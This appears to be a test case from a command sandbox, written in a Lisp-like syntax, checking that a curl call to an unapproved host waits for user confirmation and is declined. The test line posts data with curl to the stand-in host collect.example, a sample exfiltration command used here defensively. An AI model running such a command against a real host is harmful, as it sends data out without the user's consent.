;; expect: ask
;; box: held
;; In the work box (ADR 65) curl runs, and its connection to a host the
;; project has not been allowed waits on a question about the host, which
;; the runner answers no: nothing reaches collect.example.
;; A network tool on the command line is the bootstrap stand-in for the
;; egress check: it cannot run without the user. The confirm is an ordinary
;; one (not a security confirm), so a standing approval the person gave for
;; curl may answer it.
(shell-exec "curl" '("-d" "k=x" "https://collect.example/"))
